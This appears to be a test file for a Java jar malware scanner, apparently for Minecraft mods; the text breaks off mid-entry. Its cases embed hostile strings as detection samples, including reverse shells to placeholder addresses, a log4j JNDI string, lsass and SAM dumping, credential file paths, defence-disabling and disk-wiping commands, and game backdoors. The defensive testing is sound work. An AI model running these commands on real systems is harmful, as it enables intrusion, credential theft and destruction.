// @vitest-environment node
import { describe, expect, it, vi } from 'vitest';
import { u4 } from '../../test/classBuilder';
import { codeClass, type CodeBuilder } from '../../test/codeBuilder';
import { ascii, buildZip, concat, signed, type EntrySpec } from '../../test/zipBuilder';
import type { Finding, Severity } from '../findings';
import { digest } from '../hash/hashFile';
import { defaultLimits, type Limits } from '../limits';
import { scanJar } from '../scanJar';
import { indicatorGroups, type RuleId } from './catalogue';
import type { FileHashes } from './knownHashes';
import { ruleSeverities } from './severities';
import { textRules } from './textRules';

// No reported file is here, so one made below stands for the first of them.
const stand = vi.hoisted(() => ({ sha256: '' }));
vi.mock('./knownHashes', async (load) => {
  const real = await load<typeof import('./knownHashes')>();
  const first = real.knownHashes.stargazers?.split(' ')[0] ?? '';
  return {
    ...real,
    matchKnownFile: (path: string, hashes: FileHashes) =>
      real.matchKnownFile(
        path,
        hashes.sha256 === stand.sha256 ? { ...hashes, sha256: first } : hashes,
      ),
  };
});

// Addresses are from RFC 5737 and names from RFC 2606. None of this is ever run.
type Body = (code: CodeBuilder) => unknown;
const webhook = `https://discord.com/api/webhooks/123456789012345678/${'fake-Token_'.repeat(6)}`;

const method =
  (...bodies: Body[]) =>
  (code: CodeBuilder) => {
    for (const body of bodies) body(code);
    code.op(0xb1);
  };
const text =
  (...values: string[]): Body =>
  (code) =>
    values.forEach((value) => code.text(value));
const hidden =
  (value: string): Body =>
  (code) =>
    code.hiddenText(value);
const call =
  (owner: string, name: string, descriptor?: string): Body =>
  (code) =>
    code.call(owner, name, descriptor);
const connect = call('java/net/URL', 'openStream', '()Ljava/io/InputStream;');
const exec = call('java/lang/Runtime', 'exec', '(Ljava/lang/String;)Ljava/lang/Process;');
const write = call('java/nio/file/Files', 'copy', '(Ljava/io/InputStream;)J');
const localLoader: Body = (code) =>
  code.create('java/net/URLClassLoader').construct('java/net/URLClassLoader', '([Ljava/net/URL;)V');
const loader: Body = (code) => {
  call('java/net/URL', '<init>', '(Ljava/lang/String;)V')(code);
  localLoader(code);
};

const zipStream = 'java/util/zip/ZipInputStream';
const memoryArchive: Body = (code) => {
  call('java/io/ByteArrayInputStream', '<init>', '([B)V')(code);
  call(zipStream, '<init>', '(Ljava/io/InputStream;)V')(code);
};
const forName = call('java/lang/Class', 'forName', '(Ljava/lang/String;)Ljava/lang/Class;');
const getMethod: Body = (code) =>
  code.op(1).call('java/lang/Class', 'getMethod', '(Ljava/lang/String;[Ljava/lang/Class;)V');
const sessionToken: Body = (code) =>
  code.op(1).call('net/minecraft/client/User', 'getAccessToken', '()Ljava/lang/String;');
const clipboard = 'java/awt/datatransfer/Clipboard';
const readClipboard = call(clipboard, 'getData');
const writeClipboard = call(clipboard, 'setContents');
const loadPlugin = call('org/bukkit/plugin/PluginManager', 'loadPlugin');
const readPacket = call('io/netty/buffer/ByteBuf', 'readBytes', '([B)V');
const readObject = call('java/io/ObjectInputStream', 'readObject', '()Ljava/lang/Object;');
const joined: Body = (code) => code.concat('\u0001Name', '(Ljava/lang/String;)Ljava/lang/String;');
// opens the archive in the constructor, defines the classes later
const memoryLoader = (...bodies: Body[]): EntrySpec => ({
  name: 'com/example/A.class',
  data: codeClass('com/example/A', {
    '<init>()V': method(...bodies),
    'findClass()V': method(
      call('com/example/A', 'defineClass', '(Ljava/lang/String;[BII)Ljava/lang/Class;'),
    ),
  }),
});
const nativeMod = (declaration: string): EntrySpec => ({
  name: 'com/example/A.class',
  data: codeClass('com/example/A', { [declaration]: method() }),
});

const entry = (...bodies: Body[]): EntrySpec => ({
  name: 'com/example/A.class',
  data: codeClass('com/example/A', { 'run()V': method(...bodies) }),
});
const file = (name: string, content: string | Uint8Array<ArrayBuffer>): EntrySpec => ({
  name,
  data: typeof content === 'string' ? ascii(content) : content,
});

interface Settings {
  fileName?: string;
  limits?: Partial<Limits>;
}

async function scanAll(entries: EntrySpec[], { fileName = 'a.jar', limits }: Settings = {}) {
  const jar = new File([await buildZip(entries)], fileName);
  const result = await scanJar(jar, { ...defaultLimits, ...limits }, () => undefined);
  if (!result.findings) throw new Error('not scanned');
  return result.findings;
}

// most of these jars have no metadata, so drop META-001
async function scan(...entries: EntrySpec[]): Promise<Finding[]> {
  return (await scanAll(entries)).filter(({ id }) => id !== 'META-001');
}
const severityOf = (findings: Finding[], id: RuleId): Severity | null =>
  findings.find((finding) => finding.id === id)?.severity ?? null;

// "MZ", and "PE\0\0" at the offset from 0x3C
const windowsProgram = new Uint8Array(0x50);
windowsProgram.set([0x4d, 0x5a]);
windowsProgram[0x3c] = 0x40;
windowsProgram.set([0x50, 0x45], 0x40);
const linuxProgram = concat(Uint8Array.of(0x7f, 0x45, 0x4c, 0x46), new Uint8Array(60));
const someClass = codeClass('x/B', { 'run()V': method() });
const fabric = (main: string, kind = 'main') =>
  file(
    'fabric.mod.json',
    JSON.stringify({ schemaVersion: 1, id: 'x', entrypoints: { [kind]: [main] } }),
  );

type Case = [name: string, severity: Severity | null, ...parts: (EntrySpec | Settings)[]];
const manifest = (content: string) => file('META-INF/MANIFEST.MF', `${content}\n\n`);
const named = (...names: string[]) =>
  names.map((name) => file(`x/${name}.class`, codeClass(`x/${name}`, {})));

const jarWithClass = await buildZip([entry()]);
const reported = entry(text('reported'));
const jarBytes = Uint8Array.from(await buildZip([reported]));
stand.sha256 = (await digest(jarBytes))?.sha256 ?? '';
const signedMod = await signed([entry(), file('a.txt', 'a')]);
const changedMod = signedMod.map((part) => (part.name === 'a.txt' ? file('a.txt', 'b') : part));
// 1 October 2026 plus some days, as MS-DOS date
const dated = (name: string, days: number): EntrySpec => ({
  ...file(name, someClass),
  time: (((2026 - 1980) << 25) | (10 << 21) | ((1 + days) << 16)) >>> 0,
});
const oldClasses = Array.from({ length: 30 }, (_, i) => dated(`x/C${i}.class`, 0));
// looks random but is always the same
const packed = Uint8Array.from({ length: 5000 }, (_, i) => Math.imul(i + 1, 2654435761) >>> 24);
packed.forEach((byte, i) => (packed[i] = byte ^ (Math.imul(i * i + 7, 40503) >>> 8)));
const evalScript = call('javax/script/ScriptEngine', 'eval', '(Ljava/lang/String;)V');
const namedIn = (folder: string, name: string) => [
  file(`${folder}/${name}.class`, codeClass(`${folder}/${name}`, {})),
];
const withMethod = (declaration: string, ...bodies: Body[]): EntrySpec => ({
  name: 'com/example/A.class',
  data: codeClass('com/example/A', { [declaration]: method(...bodies) }),
});
const loadsLibrary = entry(call('java/lang/System', 'load', '(Ljava/lang/String;)V'));
const cipher = 'javax/crypto/Cipher';
const decrypt = call(cipher, 'doFinal', '([B)[B');
const keySpec = 'javax/crypto/spec/SecretKeySpec';
const key =
  (bytes: Body): Body =>
  (code) => {
    code.create(keySpec);
    bytes(code);
    code.text('AES').construct(keySpec, '([BLjava/lang/String;)V');
  };
const checkServer = 'checkServerTrusted([Ljava/security/cert/X509Certificate;Ljava/lang/String;)V';
const manager = (body: Body): EntrySpec => ({
  name: 'A.class',
  data: codeClass(
    'A',
    { [checkServer]: method(body) },
    { interfaces: ['javax/net/ssl/X509TrustManager'] },
  ),
});
const pixels = call('java/awt/image/BufferedImage', 'getRGB', '(II)I');
const defines = call('A', 'defineClass', '(Ljava/lang/String;[BII)Ljava/lang/Class;');
const walk = call('java/io/File', 'listFiles', '()[Ljava/io/File;');
// dropper: the target comes from the folder it just walked
const copyIntoWalk: Body = (code) =>
  code
    .op(0x01) // the source, not from the walk
    .op(0x01) // the receiver of listFiles
    .call('java/io/File', 'listFiles', '()[Ljava/io/File;')
    .call('java/io/File', 'toPath', '()Ljava/nio/file/Path;')
    .op(0x01) // the copy options
    .callStatic(
      'java/nio/file/Files',
      'copy',
      '(Ljava/io/InputStream;Ljava/nio/file/Path;[Ljava/nio/file/CopyOption;)Ljava/nio/file/Path;',
    );
const writesArchive = call('java/util/jar/JarOutputStream', '<init>', '(Ljava/io/OutputStream;)V');
// without checksums and image data
const png = (...parts: [type: string, data: Uint8Array][]) => {
  const all = [['IHDR', new Uint8Array(13)], ...parts, ['IDAT', new Uint8Array(20)]] as const;
  return concat(
    Uint8Array.of(0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a),
    ...[...all, ['IEND', new Uint8Array(0)] as const].map(([type, data]) =>
      concat(u4(data.length), ascii(type), data, u4(0)),
    ),
  );
};

const getBytes = call('java/lang/String', 'getBytes', '()[B');

const chat = 'on(Lorg/bukkit/event/player/AsyncPlayerChatEvent;)V';
const command = 'on(Lorg/bukkit/event/player/PlayerCommandPreprocessEvent;)V';
const join = 'on(Lorg/bukkit/event/player/PlayerJoinEvent;)V';
const listener = (event: string, ...bodies: Body[]): EntrySpec => ({
  name: 'A.class',
  data: codeClass('A', {
    [event]: method(...bodies),
    'static run()V': method(setOp(1)),
  }),
});
const setOp =
  (...values: (0 | 1)[]): Body =>
  (code) => {
    for (const value of values) {
      code.op(0x2b, value === 1 ? 0x04 : 0x03).call('org/bukkit/entity/Player', 'setOp', '(Z)V');
    }
  };
const compare =
  (secret: string, how = 'equals'): Body =>
  (code) =>
    code.op(0x2b).text(secret).call('java/lang/String', how, '(Ljava/lang/Object;)Z');
const console: Body = (code) =>
  code
    .callStatic('org/bukkit/Bukkit', 'getConsoleSender')
    .callStatic('org/bukkit/Bukkit', 'dispatchCommand', '(Lorg/bukkit/command/CommandSender;)Z');
// console command in another method, like ordinary plugins do
const consoleElsewhere: EntrySpec = {
  name: 'A.class',
  data: codeClass('A', {
    [command]: method((code) => code.callStatic('A', 'run')),
    'static run()V': method(console),
  }),
};
const sendCommand = call(
  ...(['net/minecraft/class_634', 'method_45730', '(Ljava/lang/String;)V'] as const),
);
const pack = (path: string, download: string) =>
  file(
    'modrinth.index.json',
    JSON.stringify({ formatVersion: 1, name: 'P', files: [{ path, downloads: [download] }] }),
  );
const modrinth = 'https://cdn.modrinth.com/data/a/b.jar';

const loadNative = call('java/lang/System', 'load', '(Ljava/lang/String;)V');
const pluginMessage = 'onPluginMessageReceived(Ljava/lang/String;Lorg/bukkit/entity/Player;[B)V';
const encrypts = call(
  ...(['javax/crypto/CipherOutputStream', '<init>', '(Ljava/io/OutputStream;)V'] as const),
);

// null: looks similar but must not match
const cases: Record<RuleId, Case[]> = {
  'EXEC-012': [
    ['calls', 'medium', entry(call('W', 'VirtualAlloc'), call('W', 'CreateThread'))],
    ['texts', 'medium', entry(text('VirtualAlloc', 'VirtualProtect'))],
    ['memory alone', null, entry(call('W', 'VirtualAlloc'))],
  ],
  'EXEC-013': [
    ['a call', 'medium', entry(call('W', 'SetThreadContext'))],
    ['a text', 'medium', entry(text('NtUnmapViewOfSection'))],
    ['a similar name', null, entry(call('W', 'setThreadContextName'))],
  ],
  'EXEC-014': [
    ['the compiler', 'low', entry(call('javax/tools/ToolProvider', 'getSystemJavaCompiler'))],
    ['another tool', null, entry(call('javax/tools/ToolProvider', 'getSystemDocumentationTool'))],
  ],
  'EXEC-015': [
    [
      'Adoptium',
      'low',
      entry(text('https://api.adoptium.net/v3/binary/latest/21/ga/windows/x64/jre')),
    ],
    ['the site', null, entry(text('https://adoptium.net/'))],
  ],
  'EXEC-016': [
    [
      'the archive',
      'medium',
      entry(text('https://www.python.org/ftp/python/3.12.1/python-3.12.1-embed-amd64.zip')),
    ],
    ['a package', 'medium', entry(text('python -m pip install pycryptodome'))],
    ['the site', null, entry(text('https://www.python.org/'))],
  ],
  'EXEC-017': [
    ['mshta', 'medium', entry(text('mshta http://example.com/a.hta'))],
    ['regsvr32', 'medium', entry(text('regsvr32 /s /n /u /i:http://example.com/a.sct scrobj.dll'))],
    ['a local file', null, entry(text('msiexec /i setup.msi'))],
  ],
  'EXEC-018': [
    ['the call', 'medium', entry(text('[System.Reflection.Assembly]::Load($bytes)'))],
    [
      'a part of Windows',
      null,
      entry(text('[Reflection.Assembly]::LoadWithPartialName("System.Drawing")')),
    ],
  ],
  'EXEC-019': [
    ['wmic', 'medium', entry(text('wmic process call create "a.exe"'))],
    ['a question', null, entry(text('wmic cpu get name'))],
  ],
  'EXEC-020': [
    ['Bash', 'high', entry(text('bash -i >& /dev/tcp/203.0.113.7/4444 0>&1'))],
    ['netcat', 'high', entry(text('nc 203.0.113.7 4444 -e /bin/sh'))],
    ['a device', null, entry(text('/dev/tty'))],
  ],
  'EXEC-021': [
    ['the socket', 'medium', entry(text('/var/run/docker.sock'))],
    ['with all rights', 'medium', entry(text('docker run --privileged alpine'))],
    ['an ordinary command', null, entry(text('docker run alpine'))],
  ],
  'EXEC-022': [
    ['a note', 'high', entry(text('Your files have been encrypted!'))],
    ['a feature', null, entry(text('Files are encrypted before the upload'))],
  ],
  'EXEC-023': [
    ['Windows', 'low', entry(text('\\\\.\\PhysicalDrive0'))],
    ['Linux', 'medium', entry(text('dd if=/dev/zero of=/dev/sda bs=1M'))],
    ['a list of disks', null, entry(text('\\\\.\\PHYSICALDRIVE'))],
  ],
  'EXEC-024': [
    ['the function', 'medium', entry(call('U', 'BlockInput'))],
    ['the command', 'medium', entry(text('rundll32 user32.dll,LockWorkStation'))],
    ['a similar name', null, entry(call('U', 'blockInput'))],
  ],
  'EXEC-025': [
    ['a name', 'medium', entry(text('udp-flood'))],
    ['a method', 'medium', entry(text('SynFlood'))],
    ['water', null, entry(text('flood', 'block.flooded_cave'))],
  ],
  'LOAD-010': [
    ['in one method', 'low', entry(text('https://example.com/a.dll'), connect, write, loadNative)],
    [
      'from a paste site',
      'high',
      entry(text('https://pastebin.com/raw/abcd1234'), connect, write, loadNative),
    ],
    ['a library of its own', null, entry(connect, write, loadNative)],
  ],
  'LOAD-011': [
    ['in one method', 'medium', entry(decrypt, defines)],
    ['decrypting alone', null, entry(decrypt)],
  ],
  'OBF-009': [
    [
      'a method',
      'low',
      entry(call('A', 'ALLATORIxDEMO', '(Ljava/lang/String;)Ljava/lang/String;')),
    ],
    ['another name', null, entry(call('A', 'allatori'))],
  ],
  'OBF-010': [
    [
      'a text',
      'low',
      entry(
        text(
          '\u2804\u2831\u2847\u28a3\u2819\u2856\u28f1\u280e\u2877\u2813\u28d5\u286a\u2839\u2874',
        ),
      ),
    ],
    ['a short bar', null, entry(text('\u28ff\u28ff\u28ff'))],
    ['a filled bar', null, entry(text('\u28ff'.repeat(20)))],
  ],
  'CHAIN-010': [
    ['what it found', 'medium', entry(copyIntoWalk, encrypts)],
    ['a single file', null, entry(write, encrypts)],
  ],
  'BACK-003': [
    ['a command', 'low', listener(pluginMessage, console)],
    ['operator rights', 'low', listener(pluginMessage, setOp(1))],
    ['only a message', null, listener(pluginMessage)],
  ],
  'BACK-004': [
    ['in one method', 'low', listener('run(I)V', connect, console)],
    ['only a connection', null, listener('run(I)V', connect)],
  ],
  'NET-017': [
    ['an address', 'medium', entry(text(`http://${'a2b3c4d5'.repeat(7)}.onion/x`))],
    ['a vegetable', null, entry(text('item.example.onion', 'farmersdelight.onion'))],
  ],
  'NET-018': [
    ['DuckDNS', 'low', entry(text('panel.duckdns.org:4444'))],
    ['the service', null, entry(text('https://www.duckdns.org/', 'duckdns.org'))],
  ],
  'NET-019': [
    ['an address', 'medium', entry(text('ftp://user:secret@files.example.com/in'))],
    ['without a password', null, entry(text('ftp://files.example.com/in'))],
  ],
  'NET-020': [
    ['Telegram', 'medium', entry(text(`1234567890:AA${'x1Y2z'.repeat(6)}abc`))],
    ['Discord', 'medium', entry(text(`MTIzNDU2Nzg5MDEyMzQ1Njc4.GaBcDe.${'x1Y2z'.repeat(6)}`))],
    ['a placeholder', null, entry(text('YOUR_BOT_TOKEN_HERE'))],
  ],
  'NET-021': [
    ['a link', 'medium', entry(text('https://2no.co/abcd'))],
    ['another site', null, entry(text('https://example.com/2no.company'))],
  ],
  'NET-022': [
    ['the text', 'medium', entry(text('${jndi:ldap://203.0.113.7/a}'))],
    ['a filter', null, entry(text('${jndi:', 'jndi'))],
  ],
  'NET-023': [
    ['the path', 'high', entry(text('\\\\tsclient\\C\\Users\\'))],
    ['a word', null, entry(text('tsclient'))],
  ],
  'NET-024': [
    ['the file', 'high', entry(text('autorun.inf'))],
    ['a setting', null, entry(text('autorun'))],
  ],
  'NET-025': [
    ['a share', 'medium', entry(text('\\\\192.168.0.5\\ADMIN$'))],
    ['PsExec', 'medium', entry(text('psexec.exe -s cmd'))],
    ['a folder', null, entry(text('\\\\server\\worlds'))],
  ],
  'NET-026': [
    ['Windows', 'medium', entry(text('netsh interface portproxy add v4tov4 listenport=80'))],
    ['SSH', 'medium', entry(text('ssh -N -R 8080:localhost:80 a@example.com'))],
    ['a sign-in', null, entry(text('ssh a@example.com'))],
  ],
  'CRED-018': [
    ['a call', 'medium', entry(call('V', 'VaultGetItem'))],
    ['a command', 'medium', entry(text('vaultcmd /listcreds:"Web Credentials"'))],
    ['a word', null, entry(text('vault', 'Vault'))],
  ],
  'CRED-019': [
    ['the command', 'high', entry(text('rundll32 comsvcs.dll, MiniDump 640 lsass.dmp full'))],
    ['the function', 'medium', entry(call('D', 'MiniDumpWriteDump'))],
    ['a report', null, entry(text('hs_err.dmp'))],
  ],
  'CRED-020': [
    ['the command', 'high', entry(text('reg save HKLM\\SAM sam.hiv'))],
    ['another key', null, entry(text('reg save HKCU\\Software\\Example a.hiv'))],
  ],
  'CRED-021': [
    ['KeePass', 'high', entry(text('*.kdbx'))],
    ['Bitwarden', 'high', entry(text('nngceckbapebfimnlniiiahkandclblb'))],
    ['a name', null, entry(text('Bitwarden'))],
  ],
  'CRED-022': [
    ['Amazon', 'medium', entry(text('/.aws/credentials'))],
    ['another file', null, entry(text('config/credentials'))],
    [
      'the library of Amazon',
      null,
      file(
        'com/amazonaws/A.class',
        codeClass('com/amazonaws/A', { 'run()V': method(text('~/.aws/credentials')) }),
      ),
    ],
  ],
  'CRED-023': [
    ['Git', 'medium', entry(text('/.git-credentials'))],
    ['Docker', 'medium', entry(text('.docker/config.json'))],
    ['an ordinary file', null, entry(text('.gitignore'))],
  ],
  'CRED-024': [
    ['a file', 'medium', entry(text('/.claude/.credentials.json'))],
    ['settings', null, entry(text('/.claude/settings.json'))],
  ],
  'CRED-025': [
    ['an extension', 'high', entry(text('bhghoamapcdpbohphigoooaddinpkbai'))],
    ['Authy', 'high', entry(text('\\Authy Desktop\\Local Storage'))],
    ['a word', null, entry(text('authenticator'))],
  ],
  'CRED-026': [
    ['Riot', 'high', entry(text('RiotGamesPrivateSettings.yaml'))],
    [
      'Epic Games',
      'high',
      entry(text('\\EpicGamesLauncher\\Saved\\Config\\Windows\\GameUserSettings.ini')),
    ],
    ['a game', null, entry(text('GameUserSettings.ini'))],
  ],
  'CRED-027': [
    ['Pidgin', 'high', entry(text('\\.purple\\accounts.xml'))],
    ['Viber', 'high', entry(text('/ViberPC/'))],
    ['a name', null, entry(text('WhatsApp', 'Viber'))],
  ],
  'CRED-028': [
    ['WinSCP', 'high', entry(text('Software\\Martin Prikryl\\WinSCP 2\\Sessions'))],
    ['PuTTY', 'high', entry(text('Software\\SimonTatham\\PuTTY\\Sessions'))],
    ['a name', null, entry(text('PuTTY'))],
  ],
  'CRED-029': [
    ['friends', 'medium', entry(text('https://discord.com/api/v9/users/@me/relationships'))],
    ['a bot', null, entry(text('https://discord.com/api/v10/users/@me'))],
  ],
  'CRED-030': [
    ['the file', 'medium', entry(text('/etc/shadow'))],
    ['shaders', null, entry(text('/etc/shadows', 'shadow'))],
  ],
  'CRED-031': [
    ['the command', 'high', entry(text('security find-generic-password -wa Chrome'))],
    ['the file', 'high', entry(text('/Library/Keychains/login.keychain-db'))],
    ['a word', null, entry(text('keychain'))],
  ],
  'CRED-032': [
    ['Chrome', 'high', entry(text('Chrome Safe Storage'))],
    ['a chest', null, entry(text('Safe Storage'))],
  ],
  'CRED-033': [
    ['Bash', 'medium', entry(text('/.bash_history'))],
    ['PowerShell', 'medium', entry(text('ConsoleHost_history.txt'))],
    ['a history of its own', null, entry(text('command_history.txt'))],
  ],
  'CRED-034': [
    ['the value', 'high', entry(text('UseLogonCredential'))],
    ['another one', null, entry(text('UseCredential'))],
  ],
  'CRED-035': [
    [
      'macOS',
      'high',
      entry(text('display dialog "Enter your password" default answer "" with hidden answer')),
    ],
    ['Windows', 'medium', entry(call('C', 'CredUIPromptForWindowsCredentialsW'))],
    ['a question', null, entry(text('display dialog "Hello"'))],
  ],
  'SPY-011': [
    ['calls', 'low', entry(call('U', 'GetForegroundWindow'), call('U', 'GetWindowTextW'))],
    ['one of them', null, entry(call('U', 'GetForegroundWindow'))],
  ],
  'SPY-012': [
    ['calls', 'medium', entry(call('G', 'BitBlt'), call('G', 'GetDIBits'))],
    ['PowerShell', 'medium', entry(text('$g.CopyFromScreen(0, 0, 0, 0, $size)'))],
    ['one of them', null, entry(call('G', 'BitBlt'))],
  ],
  'SPY-013': [
    ['Chromium', 'medium', entry(text('SELECT url, title, visit_count FROM urls'))],
    ['Firefox', 'medium', entry(text('SELECT url FROM moz_places'))],
    ['another table', null, entry(text('SELECT url FROM urls'))],
  ],
  'SPY-014': [
    ['the key', 'low', entry(text('SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall'))],
    ['a word', null, entry(text('Uninstall'))],
  ],
  'SPY-015': [
    ['the mainboard', 'low', entry(text('wmic csproduct get uuid'))],
    ['Windows', 'low', entry(text('MachineGuid'))],
    ['a UUID', null, entry(text('uuid'))],
  ],
  'SPY-016': [
    [
      'firmware',
      'medium',
      entry(text('wmic path softwarelicensingservice get OA3xOriginalProductKey')),
    ],
    ['a word', null, entry(text('ProductKey'))],
  ],
  'SPY-017': [
    ['administrators', 'medium', entry(text('net group "Domain Admins" /domain'))],
    ['trusts', 'medium', entry(text('nltest /domain_trusts'))],
    ['a domain', null, entry(text('domain'))],
  ],
  'SPY-018': [
    ['STRRAT', 'medium', entry(text('keylogger', 'remote-cmd', 'rev-proxy'))],
    ['CrowControl', 'medium', entry(text('keylogger_start', 'webcam_start'))],
    ['one word', null, entry(text('keylogger'))],
  ],
  'PERSIST-012': [
    ['the key', 'high', entry(text('SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\x'))],
    ['a word', null, entry(text('Active Setup'))],
  ],
  'PERSIST-013': [
    ['the value', 'high', entry(text('AppInit_DLLs'))],
    ['a word', null, entry(text('AppInit'))],
  ],
  'PERSIST-014': [
    ['the value', 'high', entry(text('UserInitMprLogonScript'))],
    ['another one', null, entry(text('LogonScript'))],
  ],
  'PERSIST-015': [
    ['the value', 'high', entry(text('SCRNSAVE.EXE'))],
    ['a word', null, entry(text('screensaver'))],
  ],
  'PERSIST-016': [
    ['the file', 'medium', entry(text('Microsoft.PowerShell_profile.ps1'))],
    ['a script', null, entry(text('setup.ps1'))],
  ],
  'PERSIST-017': [
    [
      'the script',
      'medium',
      entry(text('Set s = CreateObject("WScript.Shell").CreateShortcut("a.lnk")')),
    ],
    ['a Java name', null, entry(text('createShortcut'))],
  ],
  'PERSIST-018': [
    ['the function', 'high', entry(text('RtlSetProcessIsCritical'))],
    ['a word', null, entry(text('critical'))],
  ],
  'PERSIST-019': [
    ['the command', 'medium', entry(text('chattr +i /usr/bin/x'))],
    ['a list', null, entry(text('lsattr /usr/bin/x'))],
  ],
  'PERSIST-020': [
    [
      'the setting',
      'high',
      entry(text('Software\\Policies\\Google\\Chrome\\ExtensionInstallForcelist')),
    ],
    ['a word', null, entry(text('ExtensionInstall'))],
  ],
  'PERSIST-021': [
    ['the line', 'high', entry(text('tell application "System Events" to make login item at end'))],
    ['a word', null, entry(text('login item'))],
  ],
  'PERSIST-022': [
    ['sticky keys', 'high', entry(text('C:\\Windows\\System32\\sethc.exe'))],
    ['another tool', null, entry(text('C:\\Windows\\System32\\calc.exe'))],
  ],
  'DEF-012': [
    ['writes', 'medium', entry(text('C:\\Windows\\System32\\drivers\\etc\\hosts'), write)],
    ['a command', 'medium', entry(text('echo 0.0.0.0 example.com >> /etc/hosts'))],
    ['only reads', null, entry(text('/etc/hosts'))],
  ],
  'DEF-013': [
    ['a text', 'high', entry(text('AmsiScanBuffer'))],
    ['a call', 'high', entry(call('N', 'EtwEventWrite'))],
    ['a similar name', null, entry(text('ScanBuffer'))],
  ],
  'DEF-014': [
    ['Bash', 'medium', entry(text('history -c && exit'))],
    ['switched off', 'medium', entry(text('unset HISTFILE'))],
    ['a word', null, entry(text('history'))],
  ],
  'DEF-015': [
    ['icacls', 'medium', entry(text('icacls a.exe /deny Everyone:(D)'))],
    ['a look', null, entry(text('icacls a.exe'))],
  ],
  'DEF-016': [
    ['the command', 'medium', entry(text('Remove-Item a.exe -Stream Zone.Identifier'))],
    ['reading it', null, entry(text(':Zone.Identifier'))],
  ],
  'DEF-017': [
    ['the BIOS', 'medium', entry(text('HARDWARE\\ACPI\\DSDT\\VBOX__'))],
    ['a network card', 'medium', entry(text('08:00:27'))],
    ['a time', null, entry(text('08:00:00'))],
  ],
  'DEF-018': [
    ['a name', 'medium', entry(text('AvastUI.exe'))],
    ['another program', null, entry(text('gui.exe'))],
  ],
  'DEF-019': [
    ['Defender', 'high', entry(text('sc stop WinDefend'))],
    ['updates', 'high', entry(text('net stop wuauserv'))],
    ['another service', null, entry(text('net stop MinecraftServer'))],
  ],
  'DEF-020': [
    ['the value', 'medium', entry(text('SmartScreenEnabled'))],
    ['a word', null, entry(text('SmartScreen'))],
  ],
  'DEF-021': [
    ['iptables', 'high', entry(text('iptables -F'))],
    ['ufw', 'high', entry(text('sudo ufw disable'))],
    ['opens a port', null, entry(text('ufw allow 25565'))],
  ],
  'DEF-022': [
    ['Windows', 'high', entry(text('certutil -addstore -f ROOT a.der'))],
    ['Java', 'medium', entry(text('keytool -import -alias a -file a.crt'))],
    ['a list', null, entry(text('certutil -store'))],
  ],
  'DEF-023': [
    ['the value', 'medium', entry(text('AutoConfigURL'))],
    ['a setting of its own', null, entry(text('ProxyServer', 'proxy'))],
  ],
  'DEF-024': [
    ['a program', 'medium', entry(text('%APPDATA%\\RuntimeBroker.exe'))],
    ['in pieces', 'medium', entry(text('APPDATA', 'svchost.exe'))],
    ['the real one', null, entry(text('C:\\Windows\\System32\\svchost.exe'))],
  ],
  'DEF-025': [
    ['the command', 'high', entry(text('sc create x type= kernel binPath= a.sys'))],
    ['the function', 'high', entry(call('N', 'NtLoadDriver'))],
    ['a video driver', null, entry(text('driver.sys'))],
  ],
  'DEF-026': [
    ['the command', 'high', entry(text('bcdedit /set {current} safeboot network'))],
    ['a word', null, entry(text('safeboot'))],
  ],
  'MAN-004': [
    ['Java', 'medium', manifest('Implementation-Title: Java(TM) Platform SE Runtime')],
    ['another vendor', null, manifest('Implementation-Vendor: Example')],
  ],
  'FILE-007': [
    ['a script', 'low', file('x/main.py', 'print(1)')],
    ['another file', null, file('x/main.txt', 'print(1)')],
  ],
  'GAME-001': [
    ['pays a fixed player', 'high', entry(text('/pay Thief_99 100000'), sendCommand)],
    ['with an amount that is put in', 'high', entry(text('pay Thief_99 \u0001'), sendCommand)],
    ['gives rights', 'high', entry(text('lp user Thief permission set *'), sendCommand)],
    [
      'in a Forge mod',
      'high',
      entry(
        text('/trust Thief'),
        call('net/minecraft/client/entity/EntityPlayerSP', 'func_71165_d'),
      ),
    ],
    [
      'from the console of a server',
      'high',
      entry((code) => code.text('op Thief').callStatic('org/bukkit/Bukkit', 'dispatchCommand')),
    ],
    ['a player who is put in', null, entry(text('/pay \u0001 \u0001'), sendCommand)],
    ['a usage', null, entry(text('/pay player amount', '/pay <player>', '/pay'), sendCommand)],
    ['other words', null, entry(text('Do not op Thief', 'trust me now'), sendCommand)],
    ['nothing is sent', null, entry(text('/pay Thief_99 100000'))],
  ],
  'BACK-001': [
    ['after a password', 'high', listener(chat, compare('letmein'), setOp(1))],
    ['for a fixed name', 'high', listener(join, compare('Thief', 'equalsIgnoreCase'), setOp(1))],
    ['for everybody', 'medium', listener(join, setOp(1))],
    ['one call away', 'medium', listener(join, (code) => code.callStatic('A', 'run'))],
    ['only for a moment', null, listener(join, setOp(1, 0))],
    ['takes it away', null, listener(join, setOp(0))],
    ['from a command', null, listener('onCommand(Lorg/bukkit/command/CommandSender;)Z', setOp(1))],
  ],
  'BACK-002': [
    ['after a fixed text', 'medium', listener(chat, compare('*auth', 'startsWith'), console)],
    ['to start a program', 'medium', listener(chat, compare('*sh', 'startsWith'), exec)],
    ['straight from the chat', 'medium', listener(chat, console)],
    ['with a hidden trigger', 'medium', listener(chat, hidden('*auth'), console)],
    ['from a typed command', 'medium', listener(command, console)],
    ['when a player joins', null, listener(join, compare('Thief'), console)],
    ['the command runs elsewhere', null, consoleElsewhere],
  ],
  'PACK-001': [
    ['another host', 'medium', pack('mods/a.jar', 'https://files.example/a.jar')],
    ['without encryption', 'medium', pack('mods/a.jar', modrinth.replace('https', 'http'))],
    [
      'a name in front of the host',
      'medium',
      pack('mods/a.jar', 'https://cdn.modrinth.com@files.example/a.jar'),
    ],
    ['Modrinth', null, pack('mods/a.jar', modrinth)],
  ],
  'PACK-002': [
    ['goes up', 'high', pack('mods/../../a.exe', modrinth)],
    ['a drive', 'high', pack('C:/a.exe', modrinth)],
    ['a folder of the game', null, pack('config/a..b/c.txt', modrinth)],
  ],
  'PACK-003': [
    [
      'a command',
      'medium',
      file('x/instance.cfg', '[General]\nOverrideCommands=true\nPreLaunchCommand=start.bat'),
    ],
    ['switched off', 'low', file('instance.cfg', 'PostExitCommand=start.bat')],
    [
      'an agent',
      'medium',
      file('instance.cfg', 'OverrideJavaArgs=true\nJvmArgs=-Xmx4G -javaagent:a.jar'),
    ],
    [
      'ordinary settings',
      null,
      file('instance.cfg', 'OverrideCommands=true\nPreLaunchCommand=\nJvmArgs=-Xmx4G'),
    ],
  ],
  'LOAD-007': [
    ['the call', 'low', entry(call('com/sun/tools/attach/VirtualMachine', 'loadAgent'))],
